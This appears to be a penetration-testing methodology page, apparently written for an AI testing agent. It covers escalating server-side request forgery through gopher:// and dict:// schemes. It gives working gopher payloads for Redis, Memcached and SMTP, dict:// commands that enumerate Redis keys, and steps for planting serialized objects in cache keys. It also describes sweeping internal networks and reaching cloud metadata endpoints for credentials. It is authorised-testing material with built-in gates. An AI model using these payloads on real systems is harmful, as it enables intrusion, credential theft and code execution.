# SSRF — URL Schemes & Escalation

## URL scheme exploitation

Once any URL-fetching primitive is confirmed, non-`http(s)` schemes reach further than a browser normally would:
```
file://    local file read
dict://    dict://internal-host:11211/stat  — banner-grab/interact with a raw TCP service via the dict protocol's line format
sftp://    trigger an outbound SFTP connection (auth-failure timing can still confirm host/port reachability)
tftp://    trigger a UDP TFTP request — useful where only UDP egress is available
ldap://    query an internal LDAP directory (pairs with web-injection-other's LDAP Injection once reached)
gopher://  craft a raw byte stream inside the URL to smuggle a request into another protocol (Redis/Memcached/SMTP chains) — turns SSRF into a raw-socket primitive
```

### gopher payload construction

The gopher scheme takes `gopher://<host>:<port>/_<URL-encoded byte stream>`. Use an installed generator for the target protocol, not a hand-written replacement when one is missing (`rules/core.md` §5). Exegol FULL includes Gopherus at `/opt/tools/Gopherus/gopherus.py`, run with `/opt/tools/Gopherus/venv/bin/python2 /opt/tools/Gopherus/gopherus.py`; `gopherus.py` is only an interactive-shell alias. Check those paths before use; if unavailable or the required protocol is unsupported, hand back the exact missing generator/capability. The shapes below explain generated wire payloads, not authorization to build replacements:

```
# Redis SET (key-value write — e.g. plant a scheduled persistence or config item):
gopher://127.0.0.1:6379/_%0d%0a*3%0d%0a$3%0d%0aSET%0d%0a$3%0d%0akey%0d%0a$5%0d%0avalue%0d%0a*1%0d%0a$4%0d%0aQUIT%0d%0a
# (the RESP wire format: *<argc> CRLF, then $<len> CRLF <arg> CRLF per arg, all %-encoded)

# Memcached STATS (banner/enum — plain text protocol, no framing):
gopher://127.0.0.1:11211/_%0d%0astats%0d%0aquit%0d%0a

# SMTP MAIL (relay probe — EHLO then MAIL FROM / RCPT TO):
gopher://127.0.0.1:25/_%0d%0aEHLO%20canary%0d%0aMAIL%20FROM%3A%3Ctest%40canary%3E%0d%0aRCPT%20TO%3A%3Cvictim%40internal%3E%0d%0aQUIT%0d%0a
```

Key mechanics: `%0d%0a` terminates each protocol line (Redis/Memcached/SMTP); a trailing `QUIT`/final command closes the session cleanly. FastCGI needs the binary `FCGI_BEGIN_REQUEST` record, NUL bytes included. Prove it with the request that runs nothing (`skill_ref('linux-host-methodology', 'linux-discovery')` § PHP-FPM on loopback). Gopherus's fastcgi template sets `PHP_VALUE`, which stays in the pool's worker and changes other visitors' pages: only behind a `state-change` gate that says so.

**Impact discipline**: gopher-to-Redis/Memcached write primitives are server-state changes (`state-change` gate per `rules/core.md` §2) — a read-only probe (STATS, INFO, EHLO/NOOP) confirms the sink without writing anything; gate before the first write payload.

## A writable Redis: which key does the server read back

**Assumption:** what comes out of a cache is what the application put in. Readers deserialize sessions, cached values and
queued jobs from it with no signature. The write an SSRF gives matters only in a key that something reads.

**Read first.** One command a fetch, all of them reads; `SCAN`, never `KEYS *`, which holds up a busy server:

```
dict://127.0.0.1:6379/INFO:keyspace
dict://127.0.0.1:6379/SCAN:0:COUNT:100                              next page: the number it returned in place of 0
dict://127.0.0.1:6379/TYPE:%22session%5Cx3aabc%22                   the key session:abc
dict://127.0.0.1:6379/GETRANGE:%22session%5Cx3aabc%22:0:60          first bytes of a string; TTL likewise
dict://127.0.0.1:6379/LRANGE:<list>:0:0                             one entry of a list
dict://127.0.0.1:6379/XREVRANGE:<stream>:+:-:COUNT:1                last entry of a stream
```
`dict://` turns each colon into a space, so a colon inside a name is written `\x3a` between double quotes; an `-ERR` about
`CLIENT` ahead of the answer is curl's own greeting. In a gopher URL the same commands go one a line. curl's library
refuses a line end there from 8.22 on, and a `%00` from 7.72 on: a gopher URL that brings nothing while `dict://` answers
has met the client's version and no filter.

| Name and first bytes | Read back by | What a write reaches |
|---|---|---|
| `session:…`, `PHPREDIS_SESSION:<id>`; the id is your session cookie's value or its SHA-256 | the web application, at your next request | `\x04\x08`: Ruby `Marshal.load`; `name\|O:…`, `name\|a:…`: PHP `unserialize` |
| `cache:<function>:<hash>`; value opens with `\x80` and `\x04` or `\x05` | the function that cached it, at the next call with the same arguments | Python `pickle.loads` (Django's own Redis cache too) |
| a list `queues:<name>` or a stream `messages`; the body holds `O:<n>:"Class"` | a worker process, within seconds, often as another user | PHP `unserialize`: Laravel's `data.command`, Symfony Messenger's `body` |
| JSON or plain text all through | the code that uses its fields | a role, a price, a job's arguments: logic, no object |

**Test** (`state-change` gate that names the key):
1. Take the key of your own session, or a cache entry only your request makes. Keep its bytes and its `TTL`.
2. Change one harmless value of the same length (a language, a theme) and send the request that reads it. The change
   shows: this key is read, and nothing in between checks it.
3. Only then an object, as an out-of-band canary and no command: `skill_ref('web-injection-deserialization', 'python')`,
   `'php'` or `'other'` (Ruby).
4. Put the kept bytes back with their lifetime, or delete the key where it was yours alone.

A queue has no entry of your own to change, and one that breaks the worker stops everybody's jobs: add one canary entry
at most, with that said in the gate. It need not be a valid job: an object that is rebuilt and thrown away still runs
its destructor.

**Proof:** the changed value, or the canary's hit, follows your write to that key and not a write to a key of a random
name.

**Not it:** `OK` to a `SET` nothing reads; a value the application overwrites before it reads it; `-NOAUTH`; a fetch
that Redis hung up on (`detection-vectors.md`, "A port that reads as closed").

**Siblings:** Redis reached directly, and files written by its own save:
`skill_ref('internal-methodology', 'databases-redis-mongo-elastic')`. An HTTP fetcher that lets you break a line in a
header value sends commands too, once no line opens with `Host:`: PHP leaves its own out when your lines hold `host:x`
with no space.

## Upgrade to XSS

Where the SSRF'd response is reflected into the page, a `Content-Type: text/html` response from the attacker-controlled target can execute as XSS in the victim's session: a second finding.

## High-value internal targets

**A back end not yet known**: walk the internal range the application names or its errors show (`http://192.168.0.<1-254>:8080/`), then other web ports on what answers, and read status and length. It is a sweep: a `noise` gate with range, ports and rate, inside the scope.

Cloud metadata endpoints (`169.254.169.254` and the provider variants) and loopback-only services are the usual first targets, plus admin panels found in `web-recon`. Confirm a metadata endpoint with `references/metadata-endpoints.md`; when a credential/token body comes back, stop and route to the provider skill: `skill_ref('cloud-aws-methodology', 'compute-ec2-access')`, `skill_ref('cloud-azure-methodology', 'compute-vms')`, `skill_ref('cloud-gcp-methodology', 'compute-engine')` (`cloud-methodology` for provider-neutral triage).
